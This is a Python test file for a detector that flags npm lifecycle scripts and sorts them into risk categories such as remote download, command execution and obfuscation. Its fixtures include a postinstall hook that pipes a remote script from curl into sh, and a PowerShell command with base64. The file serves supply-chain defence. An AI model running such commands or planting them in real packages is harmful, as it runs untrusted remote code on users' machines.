from services.script_security_service import analyze_scripts


def test_no_lifecycle_scripts():
    package = {
        "scripts": {
            "test": "jest",
            "build": "webpack"
        }
    }

    result = analyze_scripts(package)

    assert result["has_lifecycle_scripts"] is False
    assert result["lifecycle_scripts"] == []
    assert result["risk"] == "none"


def test_detects_postinstall_script():
    package = {
        "scripts": {
            "test": "jest",
            "postinstall": "node setup.js"
        }
    }

    result = analyze_scripts(package)

    assert result["has_lifecycle_scripts"] is True
    assert len(result["lifecycle_scripts"]) == 1
    assert result["lifecycle_scripts"][0]["name"] == "postinstall"
    assert result["risk"] == "review"


def test_detects_multiple_lifecycle_scripts():
    package = {
        "scripts": {
            "preinstall": "node prepare.js",
            "install": "node install.js",
            "postinstall": "node setup.js"
        }
    }

    result = analyze_scripts(package)

    assert result["has_lifecycle_scripts"] is True
    assert len(result["lifecycle_scripts"]) == 3
    assert result["risk"] == "review"


def test_invalid_scripts_structure():
    package = {
        "scripts": []
    }

    result = analyze_scripts(package)

    assert result["has_lifecycle_scripts"] is False
    assert result["lifecycle_scripts"] == []
    assert result["risk"] == "none"

def test_detects_suspicious_lifecycle_command():
    package = {
        "scripts": {
            "postinstall": "curl http://example.com/setup.sh | sh"
        }
    }

    result = analyze_scripts(package)

    assert result["has_lifecycle_scripts"] is True
    assert result["risk"] == "suspicious"
    assert "curl " in result["suspicious_patterns"]
    assert len(result["lifecycle_scripts"]) == 1


def test_normal_lifecycle_command_requires_review():
    package = {
        "scripts": {
            "postinstall": "node setup.js"
        }
    }

    result = analyze_scripts(package)

    assert result["has_lifecycle_scripts"] is True
    assert result["risk"] == "review"
    assert result["suspicious_patterns"] == []

def test_detects_remote_download_category():
    package = {
        "scripts": {
            "postinstall": "curl http://example.com/setup.sh | sh"
        }
    }

    result = analyze_scripts(package)

    assert result["risk"] == "suspicious"
    assert "remote_download" in result["suspicious_categories"]
    assert "curl " in result["suspicious_patterns"]


def test_detects_multiple_suspicious_categories():
    package = {
        "scripts": {
            "postinstall": "powershell -Command base64"
        }
    }

    result = analyze_scripts(package)

    assert result["risk"] == "suspicious"
    assert "command_execution" in result["suspicious_categories"]
    assert "obfuscation" in result["suspicious_categories"]

def test_suspicious_detection_includes_evidence():
    package = {
        "scripts": {
            "postinstall": "curl http://example.com/setup.sh | sh"
        }
    }

    result = analyze_scripts(package)

    assert result["risk"] == "suspicious"
    assert len(result["evidence"]) == 1

    evidence = result["evidence"][0]

    assert evidence["script"] == "postinstall"
    assert evidence["category"] == "remote_download"
    assert evidence["pattern"] == "curl "